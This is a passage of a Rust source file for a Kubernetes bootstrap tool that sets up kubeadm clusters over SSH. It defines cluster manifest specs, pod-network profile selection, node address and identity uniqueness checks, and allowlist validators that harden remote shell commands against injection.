//! `delonix cluster apply -f cloud.yaml` — idempotent `kubeadm` bootstrap
//! over SSH, on already-live hosts (`kind: KubernetesCluster`). Does not create VMs — that is
//! `delonix vm create` (optionally with the golden image from `delonix image
//! vm build`). Idempotency WITHOUT a state file: each step checks the
//! real condition on the host (`remote::ssh_check`) before acting.
//!
//! **Simplifications of this v1** (see `AGENTS.md`): only `stacked` etcd
//! (co-located on the control-planes — the kubeadm default); sequential
//! (not parallel) execution across hosts; multi-control-plane HA requires
//! an explicit `spec.controlPlaneEndpoint` (kubeadm needs a stable endpoint
//! — LB/VIP — in front of several control-planes).

use super::kinds as k;
use std::path::{Path, PathBuf};
use std::process::Command;
use std::time::{Duration, Instant};

use clap::Subcommand;
use clap_complete::engine::ArgValueCandidates;
use delonix_model::{Error, Result};
use serde::Deserialize;

use super::manifest::{self, ManifestDoc};
use super::output;
use super::remote::{self, SshTarget};
use super::util::state_root;
use super::vmimage::VmImageStore;
use super::{etcd, k8s_recipes, kubeadm_config, lb, net_profiles_install, vm, vmimage};

/// `kubeadm` only auto-detects a CRI socket among a hardcoded list of
/// well-known paths (containerd/CRI-O/dockershim) — `delonix-cri`'s socket
/// (`dist/delonix-cri.service`'s `DELONIX_CRI_ADDR`) isn't one of them, so
/// without `--cri-socket` explicitly on BOTH `kubeadm init` and `kubeadm
/// join`, preflight fails trying to dial containerd's socket, which doesn't
/// exist on this image. Found live, first real end-to-end run of `cluster
/// kubeadm`/`cluster apply` (mode: vm) — this path had never gotten past VM
/// provisioning before (see AGENTS.md's "no real end-to-end test" note).
pub(crate) const DELONIX_CRI_SOCKET: &str = "unix:///run/delonix-cri.sock";

#[derive(Debug, Deserialize, schemars::JsonSchema)]
struct SshSpec {
    #[serde(default = "default_ssh_user")]
    user: String,
    /// `keyPath` is the canonical name (the one in the templates); `key` stays accepted
    /// so as not to break manifests written before this restructuring.
    #[serde(alias = "keyPath")]
    key: Option<PathBuf>,
    /// SSH port of every host in this cluster. `None` = the client's default (22).
    #[serde(default)]
    port: Option<u16>,
}

/// MANUAL `Default` (not derived) on purpose: the derive would give `user: ""`, and
/// since `ClusterSpec.ssh` is `#[serde(default)]`, a manifest WITHOUT an `ssh:` block
/// would end up with an EMPTY user instead of `delonix` — `default_ssh_user` only
/// applies when the block exists but is missing the field. Same pattern as
/// `EtcdSpec`/`KindModeSpec`.
impl Default for SshSpec {
    fn default() -> Self {
        SshSpec {
            user: default_ssh_user(),
            key: None,
            port: None,
        }
    }
}

fn default_ssh_user() -> String {
    "delonix".to_string()
}

#[derive(Debug, Deserialize, schemars::JsonSchema)]
struct EtcdSpec {
    #[serde(default = "default_etcd_mode")]
    mode: String,
    /// Only meaningful with `mode: "external"` — the dedicated etcd hosts
    /// delonix bootstraps its own CA + cluster on. Reuses `HostSpec` verbatim
    /// (same shape `controlPlane.hosts`/`workers.hosts` already use).
    #[serde(default)]
    hosts: Vec<HostSpec>,
}

impl Default for EtcdSpec {
    fn default() -> Self {
        EtcdSpec {
            mode: default_etcd_mode(),
            hosts: Vec::new(),
        }
    }
}

fn default_etcd_mode() -> String {
    "stacked".to_string()
}

#[derive(Debug, Clone, Deserialize, schemars::JsonSchema)]
struct HostSpec {
    /// `address` is the canonical name in the templates; `ip` stays for
    /// compatibility with earlier manifests.
    #[serde(alias = "address")]
    ip: String,
    hostname: Option<String>,
}

impl HostSpec {
    fn label(&self) -> String {
        self.hostname.clone().unwrap_or_else(|| self.ip.clone())
    }
}

/// Field names accepted in the `spec` of `kind: KubernetesCluster`, for the unknown-field
/// guard (`manifest::spec_fields_for`). Cluster was the last Kind outside it:
/// its sub-specs are nested, which is why it was skipped, but the TOP level is
/// as flat as any other and a typo there was ignored in silence like the rest.
/// Kept aligned with `ClusterSpec` by `manifest::examples_have_no_unknown_fields`.
pub(crate) const CLUSTER_SPEC_FIELDS: &[&str] = &[
    "cni",
    "controlPlane",
    "controlPlaneEndpoint",
    "etcd",
    "k8sVersion",
    "kind",
    "mode",
    "network",
    "podSubnet",
    "serviceSubnet",
    "ssh",
    "vm",
    "workers",
];

#[derive(Debug, Deserialize, schemars::JsonSchema)]
pub(crate) struct ClusterSpec {
    /// **The discriminator**: `kind` (containers here), `vm` (golden VMs) or
    /// `ssh` (remote hosts already live). One Kind, three paths — the common
    /// fields (k8sVersion/podSubnet/cni) are shared, the specific ones live in
    /// the mode's block.
    #[serde(default = "default_mode")]
    mode: String,
    #[serde(default)]
    ssh: SshSpec,
    #[serde(default)]
    etcd: EtcdSpec,
    #[serde(rename = "controlPlaneEndpoint")]
    control_plane_endpoint: Option<String>,
    #[serde(rename = "controlPlane", default)]
    control_plane: NodesSpec,
    #[serde(default)]
    workers: NodesSpec,
    #[serde(rename = "k8sVersion")]
    k8s_version: Option<String>,
    #[serde(rename = "podSubnet", default = "default_pod_subnet")]
    pod_subnet: String,
    #[serde(rename = "serviceSubnet", default = "default_service_subnet")]
    service_subnet: String,
    /// The pod network. `default` = the engine's own: kindnet in `mode: kind`,
    /// a node-local bridge in `mode: vm`/`ssh`, which only serves a ONE-node
    /// cluster (more nodes are refused before anything is created); `none` =
    /// install nothing, and every node stays `NotReady` until you apply your
    /// own CNI; `cilium`/`calico`/`flannel` = a selectable profile, pinned to a
    /// version and an artefact digest, installed and waited for by the
    /// bootstrap itself (see `cmd::net_profiles`).
    ///
    /// The accepted set is carried into the published JSON Schema as an
    /// `enum`, not only enforced at runtime: before this, `cni` was a plain
    /// `"type": "string"` there, so an editor validated `cni: cilum` as fine
    /// and the operator found out from DX-1701 after writing the manifest.
    /// Kept in step with `net_profiles::CNI_CHOICES` by
    /// `the_published_schema_offers_the_same_cni_values_as_the_code`.
    #[serde(default = "default_cni")]
    #[schemars(extend("enum" = ["default", "none", "cilium", "calico", "flannel"]))]
    cni: String,
    /// How the chosen pod network is configured. Only read when `cni` names a
    /// profile that reads it — a knob set on `cni: default`/`none` is REFUSED
    /// rather than ignored (DX-1702), because a dropped network setting is
    /// indistinguishable from one that was honoured until the traffic fails.
    #[serde(default)]
    network: NetworkBlock,
    #[serde(default)]
    kind: KindModeSpec,
    #[serde(default)]
    vm: VmModeSpec,
}

/// `spec.network` — the configuration of the pod network named by `spec.cni`.
///
/// Flat on purpose: every field here answers one question the bootstrap must
/// have an answer to before it runs, and each is validated by
/// `net_profiles::validate` against the chosen profile BEFORE any machine is
/// created. Nothing in this block has a per-profile default of its own; the
/// defaults live in the profile table, so there is exactly one place where
/// "the operator did not choose" becomes a value.
#[derive(Debug, Default, Deserialize, schemars::JsonSchema)]
pub(crate) struct NetworkBlock {
    /// Encapsulation / forwarding mode. Omit for the profile's default
    /// (`vxlan` everywhere it exists — the only mode that asks nothing of the
    /// network between the nodes).
    #[serde(default)]
    dataplane: Option<String>,
    /// `iptables` (default), `ipvs`, or `none` — the last meaning the CNI
    /// replaces kube-proxy, which changes the `kubeadm init` call itself and
    /// therefore cannot be turned on after the cluster exists.
    #[serde(rename = "kubeProxy", default)]
    kube_proxy: Option<String>,
    /// Pod MTU. Omit to have it computed from `nodeMtu` and the encapsulation
    /// overhead — an MTU that does not fit drops large packets in silence.
    #[serde(default)]
    mtu: Option<u32>,
    /// The nodes' own MTU, when it is not 1500. Only used to compute and
    /// bound `mtu`.
    #[serde(rename = "nodeMtu", default)]
    node_mtu: Option<u32>,
    /// `ipv4` (the only one implemented on this path — see DX-1706).
    #[serde(rename = "ipFamily", default)]
    ip_family: Option<String>,
    /// The node interface the dataplane should use, when autodetection is
    /// ambiguous. Omit to let the profile detect it.
    #[serde(default)]
    interface: Option<String>,
    /// Install Multus as an EXTENSION over the primary CNI (secondary
    /// interfaces through `NetworkAttachmentDefinition`).
    #[serde(default)]
    multus: bool,
    /// Install Hubble (Cilium's observability component).
    #[serde(default)]
    hubble: bool,
    /// Acknowledge that the chosen profile is experimental in this release.
    /// Without it, an experimental profile is refused (DX-1705) rather than
    /// silently used.
    #[serde(default)]
    experimental: bool,
    /// Install from the local artefact cache only, never from the network.
    #[serde(default)]
    offline: bool,
}

/// Field names accepted inside `spec.network`, for the nested unknown-field
/// guard. Kept aligned with [`NetworkBlock`] by
/// `net_profiles_block_fields_match_the_struct`.
pub(crate) const CLUSTER_NETWORK_FIELDS: &[&str] = &[
    "dataplane",
    "experimental",
    "hubble",
    "interface",
    "ipFamily",
    "kubeProxy",
    "mtu",
    "multus",
    "nodeMtu",
    "offline",
];

/// MANUAL `Default`, mirroring EXACTLY the `#[serde(default = ...)]` above
/// — a `ClusterSpec::default()` has to be indistinguishable from a deserialized
/// empty manifest. It exists mostly so the tests can use
/// `ClusterSpec { field: x, ..Default::default() }` and not break again
/// every time the schema gains a new field.
impl Default for ClusterSpec {
    fn default() -> Self {
        ClusterSpec {
            mode: default_mode(),
            ssh: SshSpec::default(),
            etcd: EtcdSpec::default(),
            control_plane_endpoint: None,
            control_plane: NodesSpec::default(),
            workers: NodesSpec::default(),
            k8s_version: None,
            pod_subnet: default_pod_subnet(),
            service_subnet: default_service_subnet(),
            cni: default_cni(),
            network: NetworkBlock::default(),
            kind: KindModeSpec::default(),
            vm: VmModeSpec::default(),
        }
    }
}

fn default_mode() -> String {
    "kind".to_string()
}
fn default_cni() -> String {
    "default".to_string()
}

/// Every value `spec.cni`/`--cni` may take, in every mode — the profile
/// table's own list, so the flag and the manifest cannot drift apart.
pub(crate) use super::net_profiles::CNI_CHOICES;

/// The pod-network question, answered before any machine exists (#799).
///
/// Pure, and shared by `validate()` (every manifest path) and the first line
/// of `provision_and_apply` (`cluster kubeadm`, which creates its VMs BEFORE
/// the spec it builds reaches `validate()`).
///
/// It used to live here as two hand-written refusals over a two-value list.
/// The list is now a table of PROFILES (`cmd::net_profiles`), and everything
/// this function used to decide — plus the dataplane, the kube-proxy mode, the
/// MTU, the CIDR arithmetic and the support level — is decided there, once,
/// and unit-tested without a host. What stays here is the call and the shape
/// of the request, because `provision_and_apply` has to ask the question
/// before it has a `ClusterSpec` to ask it with.
///
/// An unknown value is still DX-1701. `default` on a kubeadm cluster of more
/// than one node is NO LONGER refused (the old DX-6701): the engine resolves it
/// to Cilium, the HA default cross-node pod network (`resolved_profile`), so a
/// node-local bridge that routes nothing is never installed across nodes.
/// `mode: kind` keeps `default` as kindnet, which already routes.
fn network_request(spec: &ClusterSpec, nodes: u32) -> super::net_profiles::NetworkRequest {
    network_request_parts(
        &spec.cni,
        &spec.network,
        &spec.pod_subnet,
        &spec.service_subnet,
        &spec.mode,
        nodes,
    )
}

/// The same request, from the loose parts, for the callers that do not have a
/// `ClusterSpec` yet.
///
/// Two of them: `provision_and_apply`, which creates its VMs before the spec
/// it builds reaches `validate()`, and the `cluster kubeadm` arm, which has to
/// ask BEFORE it creates the cluster's own network. Both used to carry their
/// own copy of this sixteen-field literal; a field added to `NetworkRequest`
/// and missed in one of them is a refusal that silently stops applying on one
/// path, so there is one builder.
fn network_request_parts(
    cni: &str,
    net: &NetworkBlock,
    pod_subnet: &str,
    service_subnet: &str,
    mode: &str,
    nodes: u32,
) -> super::net_profiles::NetworkRequest {
    super::net_profiles::NetworkRequest {
        cni: cni.to_string(),
        dataplane: net.dataplane.clone(),
        kube_proxy: net.kube_proxy.clone(),
        mtu: net.mtu,
        node_mtu: net.node_mtu,
        ip_family: net.ip_family.clone(),
        interface: net.interface.clone(),
        multus: net.multus,
        hubble: net.hubble,
        experimental: net.experimental,
        offline: net.offline,
        pod_subnet: pod_subnet.to_string(),
        service_subnet: service_subnet.to_string(),
        mode: mode.to_string(),
        nodes,
    }
}

/// The resolved network plan of a spec, or the refusal that stops the run
/// before anything is created.
fn network_plan(spec: &ClusterSpec, nodes: u32) -> Result<super::net_profiles::NetworkPlan> {
    super::net_profiles::validate(&network_request(spec, nodes))
}

/// Refuses a cluster whose nodes did not resolve to DISTINCT addresses
/// (DX-6702), before a single host is prepared.
///
/// BUG FOUND LIVE (`cluster kubeadm`, 3 VMs cloned from `k8s-golden`): the
/// image carried a non-empty `/etc/machine-id` — 33 bytes, byte-identical in
/// the image and in a booted clone, while the Ubuntu cloud base it was built
/// from ships that file EMPTY on purpose. systemd derives its DHCP client
/// identifier from machine-id, so all three clones presented ONE identifier
/// (RFC 4361 `ff` + IAID + DUID-EN, systemd's enterprise number 43793 —
/// decoded off the wire), and dnsmasq keys leases by client identifier
/// whenever one is present. Three distinct MACs were therefore treated as a
/// single client: `virbr0.status` held exactly ONE lease for three running
/// domains, and it migrated to whichever clone had asked last. Each clone had
/// genuinely held that address at its own create time and persisted it, so all
/// three VM records named 192.168.122.176 — and all three were still holding
/// it at once, with ARP for it answering the FIRST clone's MAC while the lease
/// named the LAST one's.
///
/// Why the check is here and not left to the failure downstream: with every
/// node target pointing at one machine, "Preparing N host(s)" opened N
/// concurrent SSH sessions to that one machine, which then raced each other on
/// the shared remote temp paths. The operator saw
/// `mv: cannot stat '/tmp/delonix-cri'` from `delonix-cri` install — a message
/// that names neither the real host nor the real cause, and sends the reader
/// into the CRI deploy code instead of at the image. Refused here, the
/// diagnostic names the shared client identifier and the nodes that collided.
///
/// Pure, so it is testable without libvirt or SSH. `nodes` is `(label,
/// address)` in provisioning order; collisions are reported in first-seen
/// order so the same cluster reads the same way twice.
fn check_distinct_node_addresses(nodes: &[(&str, &str)]) -> Result<()> {
    let mut groups: Vec<(&str, Vec<&str>)> = Vec::new();
    for &(label, addr) in nodes {
        match groups.iter_mut().find(|(a, _)| *a == addr) {
            Some((_, labels)) => labels.push(label),
            None => groups.push((addr, vec![label])),
        }
    }
    let shared: Vec<String> = groups
        .iter()
        .filter(|(_, labels)| labels.len() > 1)
        .map(|(addr, labels)| format!("{} -> {addr}", labels.join(", ")))
        .collect();
    if shared.is_empty() {
        return Ok(());
    }
    Err(Error::coded(
        6702,
        Error::Unavailable(super::po::tf(
            "these nodes did not get distinct addresses: {groups}. A kubeadm bootstrap opens one \
             SSH session per node, so several would configure the SAME machine and the rest none \
             at all. The usual cause is a golden image with a baked-in identity: a non-empty \
             /etc/machine-id, from which systemd derives one DHCP client identifier shared by \
             every clone, and a DHCP server keys leases by that identifier — so one lease exists \
             at a time and migrates between the clones. Nothing was bootstrapped. Rebuild the \
             image with `delonix vm image build` (it empties /etc/machine-id as its last step) \
             and create the cluster again — `delonix explain DX-6702` has the detail",
            &[("groups", &shared.join("; "))],
        )),
    ))
}

/// What Kubernetes uses to tell one node from another.
///
/// «Unique hostname, MAC address, and product_uuid for every node» is the
/// FIRST of the documented node prerequisites, and the one this engine never
/// checked: «Kubernetes uses these values to uniquely identify the nodes in
/// the cluster. If these values are not unique to each node, the installation
/// process may fail.»
///
/// A node cannot answer this by itself — uniqueness is a property of the SET —
/// which is why the node preflight prints these values and refuses nothing,
/// and the comparison lives here, where every host is in view.
#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub(crate) struct NodeIdentity {
    pub hostname: String,
    /// Only interfaces with a backing device. See [`NODE_IDENTITY_COMMAND`].
    pub macs: Vec<String>,
    /// Empty when the node could not be measured — NOT a duplicate. See
    /// [`check_distinct_node_identities`].
    pub product_uuid: String,
}

/// The one command that reads an identity, run as root on the node.
///
/// **`/sys/class/net/*/device` is the filter, and it is the whole reason this
/// is not just `ip link`.** A node has interfaces whose MAC says nothing about
/// identity: `lo` is all zeros, a bridge or a dummy is all zeros or random,
/// and a veth pair is random per boot. Comparing those across hosts would
/// report two nodes as duplicates because both have `lo`, and report two
/// clones as distinct because their veths differ. An interface with a backing
/// device — physical, or a virtio NIC in a VM, both of which have the symlink —
/// is the one whose address is an identity.
///
/// `product_uuid` is mode 0400 root-only (measured 2026-12-05), so this reads
/// as root like the rest of the bootstrap; a failure to read leaves the line
/// empty rather than aborting, because an unmeasurable node is not a duplicate
/// one.
const NODE_IDENTITY_COMMAND: &str = "echo \"hostname=$(hostname 2>/dev/null)\"; \
     for i in /sys/class/net/*; do [ -e \"$i/device\" ] && \
     echo \"mac=$(cat \"$i/address\" 2>/dev/null)\"; done; \
     echo \"product_uuid=$(cat /sys/class/dmi/id/product_uuid 2>/dev/null)\"; \
     exit 0";

/// Parses [`NODE_IDENTITY_COMMAND`]'s output. Pure, so the shapes that matter —
/// a missing uuid, no physical interface at all, extra output from a login
/// shell's banner — are a unit test and not a live experiment.
pub(crate) fn parse_node_identity(text: &str) -> NodeIdentity {
    let mut id = NodeIdentity::default();
    for line in text.lines() {
        let line = line.trim();
        if let Some(v) = line.strip_prefix("hostname=") {
            id.hostname = v.trim().to_string();
        } else if let Some(v) = line.strip_prefix("mac=") {
            let v = v.trim();
            // All-zero addresses are what an interface without a real one
            // reports, and two nodes both reporting them are not two nodes
            // sharing an identity.
            if !v.is_empty() && v.chars().any(|c| c != '0' && c != ':') {
                id.macs.push(v.to_ascii_lowercase());
            }
        } else if let Some(v) = line.strip_prefix("product_uuid=") {
            id.product_uuid = v.trim().to_string();
        }
    }
    id
}

fn read_node_identity(target: &SshTarget) -> NodeIdentity {
    // Best-effort: a host that cannot answer gives an empty identity, which
    // `check_distinct_node_identities` treats as unmeasured rather than as a
    // match. Every other failure of this host has already been reported by the
    // recipes and the preflight that ran before it.
    remote::ssh_run(target, NODE_IDENTITY_COMMAND)
        .map(|out| parse_node_identity(&out))
        .unwrap_or_default()
}

/// Refuses a set of nodes that Kubernetes could not tell apart.
///
/// Returns the warnings for what could NOT be measured — a `product_uuid` the
/// node would not give up, a node with no interface carrying a backing device.
/// They are warnings and not failures on purpose: «I could not measure this»
/// and «these two are the same» are different statements, and reporting the
/// first as the second would refuse working clusters. Saying nothing at all,
/// though, is how a check comes to be trusted for a guarantee it never gave.
pub(crate) fn check_distinct_node_identities(
    nodes: &[(String, NodeIdentity)],
) -> (Vec<String>, Result<()>) {
    let mut unmeasured: Vec<String> = Vec::new();
    // (what, value -> labels). One pass per dimension, so the message names
    // WHICH of the three collided: they have different causes and different
    // remedies.
    let mut collisions: Vec<String> = Vec::new();

    let mut note = |what: &str, pairs: Vec<(&str, String)>| {
        let mut groups: Vec<(String, Vec<&str>)> = Vec::new();
        for (label, value) in pairs {
            match groups.iter_mut().find(|(v, _)| *v == value) {
                Some((_, labels)) => labels.push(label),
                None => groups.push((value, vec![label])),
            }
        }
        for (value, labels) in groups.iter().filter(|(_, l)| l.len() > 1) {
            collisions.push(format!("{what} {value} shared by {}", labels.join(", ")));
        }
    };

    note(
        "hostname",
        nodes
            .iter()
            .filter(|(_, id)| !id.hostname.is_empty())
            .map(|(label, id)| (label.as_str(), id.hostname.clone()))
            .collect(),
    );
    note(
        "product_uuid",
        nodes
            .iter()
            .filter(|(_, id)| !id.product_uuid.is_empty())
            .map(|(label, id)| (label.as_str(), id.product_uuid.clone()))
            .collect(),
    );
    note(
        "MAC",
        nodes
            .iter()
            .flat_map(|(label, id)| id.macs.iter().map(move |m| (label.as_str(), m.clone())))
            .collect(),
    );

    for (label, id) in nodes {
        if id.hostname.is_empty() {
            unmeasured.push(format!("{label}: hostname"));
        }
        if id.product_uuid.is_empty() {
            unmeasured.push(format!("{label}: product_uuid"));
        }
        if id.macs.is_empty() {
            unmeasured.push(format!("{label}: MAC of a physical interface"));
        }
    }

    if collisions.is_empty() {
        return (unmeasured, Ok(()));
    }
    (
        unmeasured,
        Err(Error::coded(
            6705,
            Error::Unavailable(super::po::tf(
                "these nodes cannot be told apart: {groups}. Kubernetes identifies a node by its \
                 hostname, its MAC address and its product_uuid, and two nodes sharing one write \
                 to the SAME Node object — the cluster then reports fewer nodes than were built, \
                 with nothing saying why. Nothing was bootstrapped. `delonix explain DX-6705` has \
                 the cause and the fix for each of the three",
                &[("groups", &collisions.join("; "))],
            )),
        )),
    )
}

/// The node count this spec resolves to — hosts in `mode: ssh` (the bootstrap
/// path always has them populated by now), replicas otherwise. The engine's
/// `default` -> Cilium selection keys on it, so it is computed once here.
fn node_count(spec: &ClusterSpec) -> u32 {
    spec.control_plane.count() + spec.workers.count()
}

/// Whether `apply_ssh` installs the node-local bridge CNI itself: only when the
/// resolved profile is `default`, i.e. a single-node cluster. A multi-node
/// `default` now resolves to Cilium (`net_profiles::resolved_profile`), so it
/// takes the profile path below, not this one. One function for the plan line
/// and the step, so the two cannot disagree.
fn installs_default_cni(spec: &ClusterSpec) -> bool {
    super::net_profiles::resolved_profile(&spec.cni, &spec.mode, node_count(spec))
        == Some(super::net_profiles::Profile::Default)
}

/// Whether `apply_ssh` installs a selectable pod-network PROFILE
/// (`cilium`/`calico`/`flannel`) — the step that did not exist and is the
/// reason a multi-node kubeadm cluster could not be brought up here. A
/// multi-node `cni: default` resolves to Cilium and reaches this path too.
fn installs_profile(spec: &ClusterSpec) -> bool {
    super::net_profiles::resolved_profile(&spec.cni, &spec.mode, node_count(spec))
        .is_some_and(|p| p.is_addon())
}

/// The CNI this spec resolves to after the engine's default-selection, as a
/// display name for the plan line and the readiness wait — «cilium», not the
/// «default» the operator wrote, when `default` resolved to it.
fn effective_cni_name(spec: &ClusterSpec) -> String {
    super::net_profiles::resolved_profile(&spec.cni, &spec.mode, node_count(spec))
        .map(|p| p.name().to_string())
        .unwrap_or_else(|| spec.cni.clone())
}

/// Whether `apply_ssh` waits for every node to be `Ready`. Never with
/// `cni: none`: the operator has not applied a CNI yet, so no node can be
/// `Ready`, and waiting would only end in the «0 nodes Ready» error.
///
/// A PROFILE always waits, whatever `wait_ready` says. The flag exists to
/// preserve the historical `cluster apply -f` timing for a path that installed
/// no CNI at all; a path that just installed one and did not look is the
/// «reports success, does nothing» failure in its purest form — the install is
/// only finished when the nodes are `Ready`.
fn waits_for_ready(spec: &ClusterSpec, wait_ready: bool) -> bool {
    if installs_profile(spec) {
        return true;
    }
    wait_ready && spec.cni != "none"
}

/// The steps `apply_ssh` announces before the first one runs. Built from the
/// same conditions as the steps themselves: a plan that promises a step
/// nobody runs is worse than no plan.
fn bootstrap_plan(spec: &ClusterSpec, wait_ready: bool) -> Vec<String> {
    let hosts = spec.control_plane.hosts.len() + spec.workers.hosts.len();
    let mut plan = vec![super::po::tf(
        "Preparing {n} host(s)",
        &[("n", &hosts.to_string())],
    )];
    if spec.etcd.mode == "external" {
        plan.push(super::po::t("Bootstrapping the etcd cluster").to_string());
    }
    plan.push(super::po::t("Bootstrapping control-plane (kubeadm init)").to_string());
    // HERE, and not at the end: `kubeadm init` has just written
    // `admin.conf`, and every step after this one can fail in a way whose
    // diagnosis needs the cached kubeconfig. DX-6704 tells the operator to
    // run `delonix cluster --name <name> -n <ns> describe daemonset <ds>`, which
    // resolves `<root>/clusters/<name>-kubeconfig.yaml` — fetched last, that
    // file did not exist yet at the moment the advice was printed, so the
    // only thing the two named commands could answer was DX-1000 "no
    // kubeconfig for cluster". Measured on a 3+2 VM cluster, 2026-10-20.
    plan.push(super::po::t("Fetching kubeconfig").to_string());
    if installs_default_cni(spec) {
        plan.push(super::po::t("Installing the default CNI (bridge, single node)").to_string());
    }
    // Right after `kubeadm init` and BEFORE the joins, which is what the
    // kubeadm documentation asks for: a node that joins a cluster with a pod
    // network already installed gets the agent scheduled onto it, instead of
    // sitting `NotReady` until something notices.
    if installs_profile(spec) {
        plan.push(super::po::tf(
            "Installing the {cni} pod network",
            &[("cni", &effective_cni_name(spec))],
        ));
        if spec.network.multus {
            plan.push(super::po::t("Installing Multus").to_string());
        }
    }
    if spec.control_plane.hosts.len() > 1 {
        plan.push(super::po::tf(
            "Joining {n} more control-plane(s)",
            &[("n", &(spec.control_plane.hosts.len() - 1).to_string())],
        ));
    }
    if !spec.workers.hosts.is_empty() {
        plan.push(super::po::tf(
            "Joining {n} worker(s)",
            &[("n", &spec.workers.hosts.len().to_string())],
        ));
    }
    if waits_for_ready(spec, wait_ready) {
        plan.push(super::po::t("Waiting for all nodes to be Ready").to_string());
    }
    plan
}

/// The nodes of a role. **Unifies the three modes**: `kind`/`vm` say how many
/// (`replicas`), `ssh` says which ones (`hosts`) — because there the machines already exist
/// and we do not create them.
#[derive(Debug, Default, Deserialize, schemars::JsonSchema)]
struct NodesSpec {
    #[serde(default)]
    replicas: Option<u32>,
    #[serde(default)]
    hosts: Vec<HostSpec>,
}

impl NodesSpec {
    /// How many nodes this role asks for, however they were declared.
    fn count(&self) -> u32 {
        if !self.hosts.is_empty() {
            self.hosts.len() as u32
        } else {
            self.replicas.unwrap_or(0)
        }
    }
}

/// `spec.kind` block — only read in `mode: kind`.
#[derive(Debug, Deserialize, schemars::JsonSchema)]
struct KindModeSpec {
    #[serde(default = "default_node_image")]
    image: String,
    #[serde(rename = "apiServerPort")]
    api_server_port: Option<u16>,
}

impl Default for KindModeSpec {
    fn default() -> Self {
        KindModeSpec {
            image: default_node_image(),
            api_server_port: None,
        }
    }
}

fn default_node_image() -> String {
    super::kindmode::DEFAULT_NODE_IMAGE.to_string()
}

/// `spec.vm` block — only read in `mode: vm`.
#[derive(Debug, Default, Deserialize, schemars::JsonSchema)]
struct VmModeSpec {
    image: Option<String>,
    network: Option<String>,
    #[serde(default)]
    vcpus: Option<u32>,
    #[serde(default)]
    memory: Option<String>,
    #[serde(rename = "sshKey", default)]
    ssh_key: Option<PathBuf>,
    #[serde(rename = "bootTimeout", default)]
    boot_timeout: Option<String>,
}

fn default_pod_subnet() -> String {
    "10.244.0.0/16".to_string()
}
fn default_service_subnet() -> String {
    "10.96.0.0/12".to_string()
}

/// `host[:port]` — only the alphabet of a hostname/IPv4/IPv6 + port. Rejects
/// empty and anything starting with `-`/`:` (avoids ambiguity with
/// flags). **Security-critical**: this value goes directly into a
/// `format!` that becomes the BODY of a remote `bash -c` command (`kubeadm
/// init --control-plane-endpoint=...`, see `kubeadm_init`/`kubeadm_join`) —
/// without this validation, a malicious manifest injects arbitrary commands
/// as root on the remote host (`;`/`` ` ``/`$()`/`|` are not blocked by
/// `remote::shell_quote`, which only protects the local ssh→bash-c boundary, not the
/// CONTENT of the script). Security-audit finding, see AGENTS.md.
pub(crate) fn valid_endpoint(s: &str) -> bool {
    !s.is_empty()
        && !matches!(s.chars().next(), Some('-') | Some(':'))
        && s.chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':'))
}

/// A real IPv4 CIDR (`10.244.0.0/16`), parsed.
///
/// **It used to be a CHARACTER-SET check** — digits, `.` and `/` and nothing
/// else — for a sound reason that it did satisfy: the value is interpolated
/// into a remote `bash -c`, so the charset is a shell-injection defence (same
/// rationale as [`valid_endpoint`]). The trouble was the promise. `"1"`,
/// `"1.2.3.4"`, `"....///"` and `"10.244.0.0/99"` all passed, and the error
/// message said «CIDR format expected» — so the real failure arrived later,
/// from `kubeadm` on a host, after machines existed.
///
/// `net_profiles::Cidr4::parse` is the parser this should always have called:
/// it keeps the charset defence (strict `u8` octets, no shorthand, no leading
/// zeros) and adds the meaning — four octets, a prefix of 0..=32. It was
/// written for the overlap arithmetic, and its own doc-comment already named
/// THIS function as the weak one; wiring them together is the whole fix.
///
/// Host bits are accepted, not refused: `Cidr4::parse` masks them off and
/// `kubeadm` does the same, so refusing `10.244.0.1/16` would be stricter than
/// the tool this value is for. IPv6 stays rejected, as it already was — the
/// charset never allowed `:` — and that is a real limit of this engine's
/// cluster CIDRs rather than something this change introduces.
fn valid_cidr(s: &str) -> bool {
    super::net_profiles::Cidr4::parse(s).is_some()
}

/// Kubernetes version (`1.31` or `1.31.2`) — only digits/`.`. Same
/// security rationale as [`valid_endpoint`] (used in
/// `kubeadm init`'s `--kubernetes-version` AND in the apt repository of
/// `k8s_recipes::k8s_host_recipes`, run on ALL hosts).
pub(crate) fn valid_version(s: &str) -> bool {
    !s.is_empty() && s.chars().all(|c| c.is_ascii_digit() || c == '.')
}

fn validate(spec: &ClusterSpec) -> Result<()> {
    if !matches!(spec.mode.as_str(), "kind" | "vm" | "ssh") {
        return Err(Error::Invalid(super::po::tf(
            "spec.mode '{mode}' invalid — use `kind` (local containers), `vm` (golden VMs) or \
             `ssh` (already-live remote hosts)",
            &[("mode", &spec.mode)],
        )));
    }
    if spec.mode == "ssh" && spec.control_plane.hosts.is_empty() {
        return Err(Error::Invalid(
            super::po::t(
                "spec.mode `ssh` requires `spec.controlPlane.hosts` — this mode does NOT create \
                 machines, they have to already exist and be reachable",
            )
            .into(),
        ));
    }
    if spec.mode != "ssh" && !spec.control_plane.hosts.is_empty() {
        return Err(Error::Invalid(super::po::tf(
            "spec.controlPlane.hosts only makes sense in `mode: ssh` (here it is `{mode}`) — in \
             kind/vm modes use `replicas`, which is delonix creating the nodes",
            &[("mode", &spec.mode)],
        )));
    }
    match spec.etcd.mode.as_str() {
        "stacked" => {}
        "external" => {
            // v1 scope: only `mode: ssh` supports external etcd — `kind`/`vm`
            // never forward `spec.etcd` into the hosts they provision (kind-mode
            // nodes are containers with no separate etcd-host concept; `mode:
            // vm`'s `provision_and_apply` only wires etcd through the
            // `--etcd-cluster` CLI flag, which always ends up as `mode: ssh`
            // internally). Rejecting here instead of silently dropping
            // `spec.etcd.hosts` avoids a silent-failure gap.
            if spec.mode != "ssh" {
                return Err(Error::Invalid(super::po::tf(
                    "etcd.mode 'external' is only supported with spec.mode 'ssh' in this version \
                     (here it is '{mode}') — use `mode: ssh` with explicit `etcd.hosts`, or \
                     `cluster kubeadm --etcd-cluster <N>`",
                    &[("mode", &spec.mode)],
                )));
            }
            if spec.etcd.hosts.is_empty() {
                return Err(Error::Invalid(
                    super::po::t(
                        "etcd.mode 'external' requires etcd.hosts (at least 1) — delonix creates \
                         and manages the etcd cluster on those hosts, they have to already exist \
                         and be reachable",
                    )
                    .into(),
                ));
            }
            if spec.etcd.hosts.len() > 1 && spec.etcd.hosts.len().is_multiple_of(2) {
                return Err(Error::Invalid(super::po::tf(
                    "etcd.hosts has {n} entries — an etcd cluster needs an ODD number of \
